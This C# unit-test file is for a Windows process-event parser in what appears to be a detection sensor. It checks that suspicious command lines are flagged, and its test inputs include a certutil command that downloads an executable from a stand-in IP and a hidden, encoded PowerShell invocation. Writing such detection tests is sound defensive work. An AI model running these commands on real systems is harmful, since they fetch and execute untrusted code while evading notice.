using Secuvara.Sensor.Parsing;

namespace Secuvara.UnitTests.Parsing;

public sealed class WindowsCommandEventParserTests
{
    [Fact]
    public void A_built_in_program_used_to_download_is_reported()
    {
        var command = WindowsCommandEventParser.Parse(Process(
            @"C:\Windows\System32\certutil.exe",
            @"certutil.exe -urlcache -split -f http://198.51.100.4/a.exe a.exe"))!;

        Assert.Equal(CollectedEventTypes.SuspiciousCommand, command.Type);
        Assert.Equal("certutil.exe", command.Target);
        Assert.Contains("certutil", command.Excerpt, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void Encoded_powershell_on_the_command_line_is_reported() =>
        Assert.Equal(
            CollectedEventTypes.SuspiciousCommand,
            WindowsCommandEventParser.Parse(Process(
                @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell.exe -nop -w hidden -enc SQBFAFgA"))!.Type);

    [Fact]
    public void An_ordinary_command_is_ignored() =>
        Assert.Null(WindowsCommandEventParser.Parse(Process(
            @"C:\Windows\System32\certutil.exe", "certutil.exe -hashfile report.pdf SHA256")));

    [Fact]
    public void A_command_without_its_line_is_ignored() =>
        Assert.Null(WindowsCommandEventParser.Parse(Process(@"C:\Windows\System32\cmd.exe", commandLine: null)));

    [Fact]
    public void Other_records_are_ignored() =>
        Assert.Null(WindowsCommandEventParser.Parse("""
            <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
              <System><EventID>4624</EventID>
                <TimeCreated SystemTime="2026-12-24T19:40:00.0000000Z" /><EventRecordID>5</EventRecordID></System>
            </Event>
            """));

    private static string Process(string program, string? commandLine) => $"""
        <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
          <System>
            <EventID>4688</EventID>
            <TimeCreated SystemTime="2026-12-24T19:40:00.0000000Z" />
            <EventRecordID>7</EventRecordID>
          </System>
          <EventData>
            <Data Name="NewProcessName">{program}</Data>
            <Data Name="SubjectUserName">alice</Data>
            {(commandLine is null ? "" : $"<Data Name=\"CommandLine\">{commandLine}</Data>")}
          </EventData>
        </Event>
        """;
}
